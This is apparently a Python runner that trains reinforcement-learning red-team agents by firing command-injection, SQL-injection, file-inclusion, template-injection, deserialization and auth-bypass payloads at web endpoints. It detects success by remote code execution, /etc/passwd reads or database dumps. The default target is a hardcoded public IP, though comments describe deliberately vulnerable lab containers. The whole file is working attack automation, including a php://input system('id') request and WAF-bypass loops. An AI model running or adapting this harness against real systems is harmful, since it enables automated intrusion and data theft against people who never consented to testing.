#!/usr/bin/env python3
"""ARES - Overnight Curriculum Training Runner
Systematically trains each specialist through every technique in the curriculum.
Tracks progress, records results, and can resume from checkpoint.

Usage:
  python3 scripts/run_curriculum.py --all                    # Run everything
  python3 scripts/run_curriculum.py --specialist cmdi        # One specialist
  python3 scripts/run_curriculum.py --resume                 # Resume from last checkpoint
  python3 scripts/run_curriculum.py --status                 # Show progress
"""

import argparse
import asyncio
import json
import os
import sys
import time
from pathlib import Path

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.stdout.reconfigure(line_buffering=True)

from engine.exploit_taxonomy import ALL_TECHNIQUES, SPECIALIST_TECHNIQUES, stats as taxonomy_stats
from engine import metrics_db

PROGRESS_FILE = Path('data/curriculum_progress.json')
RESULTS_FILE = Path('data/curriculum_results.json')


def load_progress() -> dict:
    if PROGRESS_FILE.exists():
        try:
            return json.load(open(PROGRESS_FILE))
        except:
            pass
    return {'techniques': {}, 'last_updated': 0, 'total_passed': 0, 'total_mastered': 0}


def save_progress(progress: dict):
    PROGRESS_FILE.parent.mkdir(parents=True, exist_ok=True)
    progress['last_updated'] = time.time()
    with open(PROGRESS_FILE, 'w') as f:
        json.dump(progress, f, indent=2)


def load_results() -> list:
    if RESULTS_FILE.exists():
        try:
            return json.load(open(RESULTS_FILE))
        except:
            pass
    return []


def save_results(results: list):
    RESULTS_FILE.parent.mkdir(parents=True, exist_ok=True)
    with open(RESULTS_FILE, 'w') as f:
        json.dump(results[-1000:], f, indent=2)


def show_status():
    progress = load_progress()
    tax = taxonomy_stats()

    print(f'\n\033[91m{"="*65}\033[0m')
    print(f'\033[97m  ARES CURRICULUM STATUS\033[0m')
    print(f'\033[91m{"="*65}\033[0m')
    print(f'  Total techniques: {tax["total_techniques"]}')
    print(f'  Total payloads:   {tax["total_payloads"]}')
    print(f'  Total CVEs:       {tax["total_cves"]}')

    total_passed = 0
    total_mastered = 0
    total_techniques = 0

    print(f'\n  Per specialist:')
    for sid, data in sorted(tax['per_specialist'].items()):
        n_tech = data['techniques']
        total_techniques += n_tech
        passed = sum(1 for tid, info in progress.get('techniques', {}).items()
                     if tid.startswith(sid + '.') and info.get('status') in ('PASSED', 'MASTERED'))
        mastered = sum(1 for tid, info in progress.get('techniques', {}).items()
                       if tid.startswith(sid + '.') and info.get('status') == 'MASTERED')
        total_passed += passed
        total_mastered += mastered

        bar_len = 30
        pct = passed / max(1, n_tech)
        filled = int(bar_len * pct)
        bar = '\033[92m' + '█' * filled + '\033[90m' + '░' * (bar_len - filled) + '\033[0m'
        print(f'    {sid:6s}: {bar} {passed:3d}/{n_tech:3d} ({pct*100:5.1f}%) [{mastered} mastered]')

    print(f'\n  Overall: {total_passed}/{total_techniques} passed, {total_mastered} mastered')

    if progress.get('last_updated'):
        import datetime
        dt = datetime.datetime.fromtimestamp(progress['last_updated'])
        print(f'  Last updated: {dt.strftime("%Y-%m-%d %H:%M:%S")}')

    print(f'\033[91m{"="*65}\033[0m\n')


async def discover_endpoints(target, port):
    """Discover live endpoints on the target for curriculum training."""
    from tools.red.web_exploit import _http_request
    endpoints = [
        # Curriculum-specific targets (deployed by deploy_curriculum.py)
        '/cgi-bin/exec', '/cgi-bin/filtered',   # CMDi targets
        '/sqli.php',                             # SQLi target
        '/lfi.php',                              # LFI/path traversal target
        '/ssti.php',                             # SSTI target
        '/deser.php',                            # Deserialization target
        '/auth.php',                             # Auth bypass target
        # Legacy targets (may or may not exist)
        '/', '/cgi-bin/', '/cgi-bin/health', '/cgi-bin/status',
        '/cgi-bin/admin_panel', '/cgi-bin/nettools', '/cgi-bin/.debug',
        '/ping.php', '/lookup.php', '/page.php', '/view.php', '/api.php',
        '/status.php', '/info.php', '/index.php',
        '/admin/', '/.backup/', '/uploads/', '/flag.txt',
        '/.backup/config.php.bak', '/robots.txt',
    ]
    live = {}
    for ep in endpoints:
        try:
            st, body, _ = await _http_request(target, port, ep, timeout=3)
            if st == 200 and len(body) > 10:
                live[ep] = body[:300]
        except:
            pass
    return live


async def train_technique(technique, target, port, meta, distiller, progress, live_endpoints=None):
    """Train one technique against the live target.

    Discovers real endpoints, sends real payloads, and updates
    both the DQN neural network and the legacy Q-table based
    on actual server responses. A technique PASSES when we
    achieve RCE with at least one of its payloads.
    """
    from agents.red_team.specialist_base import AttackContext
    from tools.red.web_exploit import _http_request
    from engine.exploit_evolution import score_response
    import urllib.parse

    tid = technique.id
    spec = meta.specialists.get(technique.specialist)
    if not spec:
        return False

    print(f'    Training {tid}: {technique.name}...', flush=True)

    # Use pre-discovered endpoints or discover now
    if live_endpoints is None:
        live_endpoints = await discover_endpoints(target, port)

    # Map specialists to REAL-WORLD Docker targets
    # Blog:9001, FileServer:9002, API Gateway:9003, UserMgmt:9004, ConfigPanel:9005
    # Each specialist tries MULTIPLE targets — first success wins
    SPECIALIST_TARGETS = {
        'cmdi':  [
            (9005, '/index.php?action=nettools&tool=ping'),  # Config Panel — WAF filtered, newline bypass
            (9003, '/api/health'),           # API Gateway — filtered CMDi
            (9001, '/api.php?endpoint=health'),  # Blog API — filtered CMDi
            (port, '/cgi-bin/exec'),         # Native — direct eval
        ],
        'sqli':  [
            (9001, '/index.php?page=search'),  # Blog — SQLi in legacy search (string context)
            (9001, '/index.php?page=post'),     # Blog — SQLi in post ID (numeric context)
            (port, '/sqli.php'),                # Native — direct SQLi
        ],
        'path':  [
            (9005, '/index.php?action=files'),  # Config Panel — LFI via include() (supports ALL PHP wrappers)
            (9002, '/download'),                # FileServer — path traversal + SSTI in error
            (9001, '/index.php'),               # Blog — LFI in template loader
            (port, '/lfi.php'),                 # Native — direct LFI
        ],
        'ssti':  [
            (9002, '/download'),   # FileServer — Jinja2 SSTI in error page (REAL Jinja2)
            (9002, '/search'),     # FileServer — Jinja2 SSTI in search results
            (port, '/ssti.php'),   # Native — PHP eval SSTI
        ],
        'deser': [
            (9005, '/index.php?action=config'),  # Config Panel — PHP unserialize (SystemCommand gadget)
            (9002, '/api/import'),               # FileServer — YAML unsafe_load (Python RCE)
            (9003, '/api/session'),              # API Gateway — node-serialize
            (port, '/deser.php'),                # Native — PHP deser
        ],
        'auth':  [
            (9004, '/index.php'),   # User Mgmt — IDOR, mass assign, header bypass, default creds, JWT
            (9001, '/admin.php'),   # Blog — default creds, cookie/header bypass
            (9003, '/api/admin'),   # API Gateway — JWT none algorithm
            (port, '/auth.php'),    # Native — multi-bypass
        ],
        'brute': [
            (9004, '/index.php'),   # User Mgmt — credential testing
            (9001, '/admin.php'),   # Blog — brute force login
        ],
    }
    # Get target port + endpoint combos for this specialist
    spec_targets = SPECIALIST_TARGETS.get(technique.specialist, [(port, '/')])
    # Build (port, endpoint) pairs to try
    relevant_targets = spec_targets[:5]

    # Helper: build URL with proper ? vs & joining
    def build_url(ep, params_str):
        sep = '&' if '?' in ep else '?'
        return f'{ep}{sep}{params_str}'

    # Build context for neural Q-learner
    ctx = AttackContext(target=target, port=port, endpoints=[ep for _, ep in relevant_targets])

    # Smart param selection based on specialist type AND target endpoint
    if technique.specialist == 'cmdi':
        params = ['host', 'target', 'cmd', 'c', 'exec', 'command']
    elif technique.specialist == 'sqli':
        params = ['q', 'search', 'id', 'user', 'query', 'name']
    elif technique.specialist == 'path':
        params = ['file', 'f', 'path', 'page', 'p', 'template']
    elif technique.specialist == 'ssti':
        params = ['file', 'name', 'q', 'template', 'input', 'search']
    elif technique.specialist == 'deser':
        params = ['data', 'config', 'payload', 'object', 'input']
    elif technique.specialist == 'auth':
        params = ['role', 'admin', 'auth', 'token', 'username', 'password']
    else:
        params = ['cmd', 'c', 'exec', 'action', 'input', 'target']

    successes = 0
    attempts = 0

    # ── Specialist-specific payload delivery ──
    # Each endpoint needs payloads delivered differently:
    #   CMDi: ?cmd=PAYLOAD (direct injection)
    #   SQLi: ?id=PAYLOAD or ?search=PAYLOAD (SQL context)
    #   Path: ?file=PAYLOAD (path/URL context)
    #   SSTI: ?name=PAYLOAD (template context)
    #   Deser: ?action=debug&data=PAYLOAD (base64 serialized)
    #   Auth: ?action=admin&PAYLOAD (structured params)
    #   Brute: Network socket connections (not HTTP params)

    for payload in technique.payloads[:10]:
        if not payload:
            continue
        attempts += 1

        # Build the right URL for this specialist + payload
        for t_port, ep in relevant_targets:
            for param in params[:5]:
                try:
                    # Build the URL — use proper param for the endpoint
                    enc = urllib.parse.quote(payload)

                    # Deserialization: base64 encode for PHP targets
                    if technique.specialist == 'deser':
                        import base64
                        if payload.startswith('O:') or payload.startswith('{') or payload.startswith('a:'):
                            b64 = base64.b64encode(payload.encode()).decode()
                            url = build_url(ep, f'data={urllib.parse.quote(b64)}')
                        else:
                            url = build_url(ep, f'data={enc}')

                    # Auth: handle credential pairs and header bypasses
                    elif technique.specialist == 'auth':
                        if ':' in payload and technique.id.startswith('auth.creds'):
                            user, pwd = payload.split(':', 1)
                            url = build_url(ep, f'action=login&username={urllib.parse.quote(user)}&password={urllib.parse.quote(pwd)}')
                        elif 'X-Forwarded-For' in payload or 'X-Real-IP' in payload or 'X-Original' in payload:
                            hdr_parts = payload.split(': ', 1)
                            if len(hdr_parts) == 2:
                                st, body, _ = await _http_request(target, t_port,
                                    build_url(ep, 'action=admin&cmd=id'), timeout=5,
                                    headers={hdr_parts[0]: hdr_parts[1]})
                                url = build_url(ep, 'action=admin')
                            else:
                                url = build_url(ep, f'{param}={enc}')
                        elif payload.startswith('id='):
                            url = build_url(ep, f'action=profile&{payload}')
                        elif '=' in payload:
                            url = build_url(ep, f'action=admin&{payload}')
                        else:
                            url = build_url(ep, f'action=admin&{param}={enc}')

                    # Everything else: just use the specialist's param
                    else:
                        url = build_url(ep, f'{param}={enc}')

                    # Handle php://input (needs POST body)
                    if 'php://input' in payload:
                        st, body, _ = await _http_request(target, t_port,
                            f'{ep}?file=php://input', method='POST',
                            body="<?php system('id'); ?>", timeout=5,
                            headers={'Content-Type': 'application/x-www-form-urlencoded'})
                    else:
                        st, body, _ = await _http_request(target, t_port, url, timeout=5)

                    rce = 'uid=' in body and 'gid=' in body
                    fitness = score_response(st, body)

                    # Specialist-specific success detection
                    # Not everything is RCE — SQLi success is data extraction,
                    # Auth success is getting admin access, etc.
                    specialist_success = rce
                    if not specialist_success:
                        if technique.specialist == 'sqli':
                            # SQLi success: data extraction, error disclosure, or auth bypass
                            specialist_success = (
                                ('admin' in body and ('user' in body.lower() or 'role' in body.lower())) or
                                'flag_user' in body or
                                'Sup3r' in body or  # password from DB
                                'information_schema' in body.lower() or
                                ('Error' in body and ('mysql' in body.lower() or 'syntax' in body.lower())) or
                                ('| admin' in body) or  # Data dump format
                                body.count('<pre>') >= 3  # Multiple rows returned (data dump)
                            )
                            if specialist_success:
                                fitness = max(fitness, 0.8)
                        elif technique.specialist == 'auth':
                            # Auth success: admin access, token, or authenticated response
                            specialist_success = (
                                'admin_access' in body or
                                'authenticated' in body.lower() and 'true' in body.lower() or
                                'token' in body.lower() and '"eyJ' in body or
                                'CURRAHEE' in body
                            )
                            if specialist_success:
                                fitness = max(fitness, 0.9)
                        elif technique.specialist == 'path':
                            # Path success: file read (not just RCE)
                            specialist_success = (
                                rce or
                                ('root:' in body and '/bin/' in body) or  # /etc/passwd read
                                'PD9waH' in body  # base64 PHP source
                            )
                            if specialist_success and not rce:
                                fitness = max(fitness, 0.9)
                        elif technique.specialist == 'ssti':
                            # SSTI success: math evaluation or code execution
                            specialist_success = (
                                rce or
                                ('49' in body and '{{7' not in body and '7*7' not in body) or
                                'config' in body.lower() and 'SECRET' in body or
                                '__class__' in body or
                                'subprocess' in body or 'Popen' in body or
                                ('uid=' in body)  # RCE via SSTI
                            )
                            if specialist_success:
                                fitness = max(fitness, 0.7)
                        elif technique.specialist == 'deser':
                            # Deser success: RCE or class instantiation evidence
                            specialist_success = (
                                rce or
                                'uid=' in body or  # Command executed via __destruct
                                'AdminAction' in body
                            )

                    # Update BOTH neural DQN and legacy Q-table
                    state = spec.get_specialist_state_key(ctx)
                    reward = 10.0 if specialist_success else fitness * 5 - 1
                    spec.neural_q.update(state, technique.category, reward, state,
                                         done=specialist_success, context={'endpoints': [e for _, e in relevant_targets]})
                    spec.update_q_value(state, technique.category, reward, state)

                    if specialist_success:
                        successes += 1
                        label = 'RCE' if rce else 'SUCCESS'
                        print(f'      \033[92m✓ {label} with payload on {url[:60]}\033[0m', flush=True)
                        break
                    elif fitness > 0.3:
                        print(f'      \033[93m~ Partial ({fitness:.1f}) on {url[:60]}\033[0m', flush=True)
                except:
                    pass
            if successes > 0:
                break

    # ── Test bypass variants ──
    for defense, bypasses in technique.bypasses.items():
        if successes > 0:
            break
        for bypass_payload in bypasses[:3]:
            attempts += 1
            for t_port, ep in relevant_targets[:3]:
                for param in params[:3]:
                    try:
                        enc = urllib.parse.quote(bypass_payload)
                        st, body, _ = await _http_request(target, t_port, f'{ep}?{param}={enc}', timeout=5)
                        rce = 'uid=' in body and 'gid=' in body
                        fitness = score_response(st, body)

                        state = spec.get_specialist_state_key(ctx)
                        reward = 10.0 if rce else fitness * 5 - 1
                        spec.neural_q.update(state, technique.category, reward, state,
                                             done=rce, context={'endpoints': [e for _, e in relevant_targets]})
                        spec.update_q_value(state, technique.category, reward, state)

                        if rce:
                            successes += 1
                            print(f'      \033[92m✓ RCE with bypass ({defense}) on {ep}?{param}=\033[0m', flush=True)
                            break
                    except:
                        pass
                if successes > 0:
                    break
            if successes > 0:
                break

    # ── Record result ──
    status = 'PASSED' if successes >= 1 else 'TRAINING'
    progress['techniques'][tid] = {
        'status': status,
        'attempts': attempts,
        'successes': successes,
        'last_tested': time.time(),
        'specialist': technique.specialist,
        'difficulty': technique.difficulty,
    }

    icon = '✓' if status == 'PASSED' else '✗'
    color = '92' if status == 'PASSED' else '91'
    print(f'    \033[{color}m  {icon} {tid}: {status} ({successes}/{attempts})\033[0m', flush=True)

    return status == 'PASSED'


async def run_curriculum(specialist_filter=None, resume=False, target='44.222.186.39', port=80):
    """Run the full curriculum training pipeline."""
    from agents.red_team.meta_coordinator import MetaCoordinator
    from engine.distillation import Distiller
    from pathlib import Path

    meta = MetaCoordinator()
    distiller = Distiller()
    progress = load_progress()
    results = load_results()

    # Filter techniques
    techniques = ALL_TECHNIQUES
    if specialist_filter:
        techniques = [t for t in techniques if t.specialist == specialist_filter]

    # Sort by difficulty
    techniques.sort(key=lambda t: (t.difficulty, t.id))

    # Skip already passed if resuming
    if resume:
        techniques = [t for t in techniques
                      if progress.get('techniques', {}).get(t.id, {}).get('status') not in ('PASSED', 'MASTERED')]

    total = len(techniques)
    passed = sum(1 for t in ALL_TECHNIQUES
                 if progress.get('techniques', {}).get(t.id, {}).get('status') in ('PASSED', 'MASTERED'))

    print(f'\n\033[91m{"="*65}\033[0m', flush=True)
    print(f'\033[97m  ARES CURRICULUM TRAINING\033[0m', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)
    print(f'  Target: {target}:{port}', flush=True)
    print(f'  Techniques to train: {total}', flush=True)
    print(f'  Already passed: {passed}/{len(ALL_TECHNIQUES)}', flush=True)
    if specialist_filter:
        print(f'  Specialist: {specialist_filter}', flush=True)
    print(f'\033[91m{"="*65}\033[0m\n', flush=True)

    session_passed = 0
    session_failed = 0
    start_time = time.time()

    # Curriculum targets run on different ports (Docker containers):
    #   Port 80:   Native Apache (CMDi, SQLi, LFI, SSTI, Deser, Auth) — AWS only
    #   Port 8081: PHP+MySQL Docker
    #   Port 8082: Flask/Jinja2 (SSTI + Pickle + YAML)
    #   Port 8083: Java (deserialization + expression eval)
    #   Port 8084: Node.js (prototype pollution + EJS)
    #   Port 8085: PHP+PostgreSQL (pg_sleep, COPY PROGRAM)
    #   Port 6380: Redis
    #   Port 27018: MongoDB
    #   Port 2121: FTP

    # Map specialists to their target ports + endpoints
    # Docker targets on 8081-8085, native on port 80 (AWS only)
    SPECIALIST_PORTS = {
        'cmdi':  [(8083, '/exec'), (port, '/cgi-bin/exec'), (port, '/cgi-bin/filtered')],
        'sqli':  [(8085, '/sqli.php'), (port, '/sqli.php')],
        'path':  [(port, '/lfi.php'), (8081, '/lfi.php')],
        'ssti':  [(8082, '/ssti'), (port, '/ssti.php')],
        'deser': [(8082, '/deserialize'), (8082, '/yaml'), (port, '/deser.php')],
        'auth':  [(port, '/auth.php')],
        'brute': [],
    }

    # Discover endpoints across all ports
    all_live = {}
    ports_to_scan = set([port, 8081, 8082, 8083, 8084, 8085])
    for scan_port in ports_to_scan:
        try:
            eps = await discover_endpoints(target, scan_port)
            for ep, body in eps.items():
                all_live[f':{scan_port}{ep}'] = body
        except:
            pass
    print(f'  \033[90mDiscovered {len(all_live)} live endpoints across {len(ports_to_scan)} ports\033[0m', flush=True)

    # Group by specialist
    by_specialist = {}
    for t in techniques:
        by_specialist.setdefault(t.specialist, []).append(t)

    for sid, techs in sorted(by_specialist.items()):
        print(f'\n  \033[96m▶ {sid.upper()} SPECIALIST ({len(techs)} techniques)\033[0m', flush=True)
        print(f'  {"─"*55}', flush=True)

        for i, technique in enumerate(techs):
            result = await train_technique(
                technique, target, port, meta, distiller, progress,
                live_endpoints=all_live
            )
            if result:
                session_passed += 1
            else:
                session_failed += 1

            # Save progress every 5 techniques
            if (i + 1) % 5 == 0:
                save_progress(progress)
                # Save neural DQN models
                for s_id, spec in meta.specialists.items():
                    spec.save_model()
                # Also save legacy Q-tables for compatibility
                model_data = {'meta_q_table': meta.q_table, 'specialists': {}}
                for s_id, spec in meta.specialists.items():
                    model_data['specialists'][s_id] = {
                        'q_table': spec.q_table, 'epsilon': spec.epsilon,
                    }
                Path('data/models').mkdir(parents=True, exist_ok=True)
                with open('data/models/specialist_qtables.json', 'w') as f:
                    json.dump(model_data, f, indent=2)

    # Final save
    save_progress(progress)
    elapsed = time.time() - start_time

    # Record session result
    results.append({
        'timestamp': time.time(),
        'elapsed': elapsed,
        'passed': session_passed,
        'failed': session_failed,
        'total_passed': sum(1 for t in progress.get('techniques', {}).values()
                            if t.get('status') in ('PASSED', 'MASTERED')),
        'total_techniques': len(ALL_TECHNIQUES),
    })
    save_results(results)

    # Summary
    total_passed = sum(1 for t in progress.get('techniques', {}).values()
                       if t.get('status') in ('PASSED', 'MASTERED'))

    print(f'\n\033[91m{"="*65}\033[0m', flush=True)
    print(f'\033[97m  SESSION COMPLETE\033[0m', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)
    print(f'  Duration: {elapsed/60:.1f} minutes', flush=True)
    print(f'  This session: {session_passed} passed, {session_failed} failed', flush=True)
    print(f'  Overall: {total_passed}/{len(ALL_TECHNIQUES)} techniques passed', flush=True)
    print(f'\033[91m{"="*65}\033[0m\n', flush=True)


def main():
    parser = argparse.ArgumentParser(description='ARES Curriculum Training')
    parser.add_argument('--all', action='store_true', help='Train all techniques')
    parser.add_argument('--specialist', type=str, help='Train specific specialist (cmdi/sqli/path/ssti/deser/auth/brute)')
    parser.add_argument('--resume', action='store_true', help='Resume from last checkpoint')
    parser.add_argument('--status', action='store_true', help='Show curriculum progress')
    parser.add_argument('--target', type=str, default='44.222.186.39', help='Target IP')
    parser.add_argument('--port', type=int, default=80, help='Target port')
    args = parser.parse_args()

    if args.status:
        show_status()
        return

    if not args.all and not args.specialist:
        parser.print_help()
        print('\nExamples:')
        print('  python3 scripts/run_curriculum.py --status')
        print('  python3 scripts/run_curriculum.py --all --resume')
        print('  python3 scripts/run_curriculum.py --specialist cmdi')
        return

    asyncio.run(run_curriculum(
        specialist_filter=args.specialist,
        resume=args.resume,
        target=args.target,
        port=args.port,
    ))


if __name__ == '__main__':
    main()
